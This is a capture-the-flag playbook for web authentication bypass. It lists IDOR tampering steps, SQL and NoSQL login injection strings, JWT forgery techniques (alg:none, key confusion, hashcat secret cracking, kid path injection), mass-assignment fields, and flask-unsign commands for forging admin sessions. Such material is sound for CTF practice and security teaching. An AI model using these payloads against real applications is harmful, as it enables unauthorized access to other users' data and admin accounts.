# Auth bypass, JWT & IDOR playbook

GATED-class: the flag is behind a check, not a data store. Break the check.

## IDOR / BOLA
1. Find the object reference: `/order/1043`, `?id=7`, `{"user_id":7}`, a cookie, a filename.
2. Tamper: `+1/-1`, `0`, negative, another user's id (grab ids from other responses), UUID from a list endpoint.
3. Test **every** verb and endpoint, not just GET — `DELETE /user/1`, `POST /transfer {"from":OTHER}`.
4. Second-order: an id you set in step A that's trusted in step B.
5. Flag = admin's/other user's object, id `1`/`0`, the "first" record.

## Login / logic bypass
- Response trust: server returns `{"success":false,"isAdmin":false}` and the client gates on it — flip it if any later request re-sends it.
- SQLi in login: `admin'-- -`, `' OR 1=1-- -` (see sqli.md).
- NoSQLi: `{"user":"admin","pass":{"$ne":""}}` / `user[$ne]=x&pass[$ne]=x`.
- Default/weak creds, password-reset token leaked in response/email, OTP brute or race.

## JWT attacks
Decode first (`jwt` cli / jwt.io / base64). Then:
- **alg:none** — set header `{"alg":"none"}`, drop the signature, flip claims.
- **alg confusion RS256→HS256** — re-sign with the server's *public* key as the HMAC secret:
  ```
  jwt_tool token -X k -pk public.pem      # or manual: HMAC-SHA256(header.payload, pubkey)
  ```
- **weak HS256 secret** — `hashcat -m 16500 token.txt wordlist`.
- **claim tampering** — `role:admin`, `user:admin`, `is_admin:true`, `sub:1`.
- **kid injection** — `kid` used in a file path (`../../dev/null` → empty key → HS with known key) or SQL.

## Mass assignment / parameter tampering
Send fields the UI never showed:
```json
{"username":"x","password":"y","role":"admin","isAdmin":true,"verified":true}
```
Diff a GET of the object against what POST/PUT accepts — extra writable fields are the bug. Also try nested (`{"user":{"role":"admin"}}`) and `__proto__` (Node prototype pollution) → sets a global default that flips an admin check elsewhere.

## Session / cookie
- Decode & tamper flat cookies (`admin=0`→`1`, base64/JSON).
- Flask `session` cookie signed with a guessable/leaked `SECRET_KEY` → forge with `flask-unsign`:
  ```
  flask-unsign --unsign --cookie "<cookie>" --wordlist secrets.txt
  flask-unsign --sign --cookie "{'admin':True}" --secret '<key>'
  ```
  (Leak the key via SSTI `{{config}}` or source, then forge an admin session.)

## Where the flag lives
Admin-only page/endpoint, another user's record, a `/flag` route that checks `is_admin`, or the forged session simply unlocking the UI.
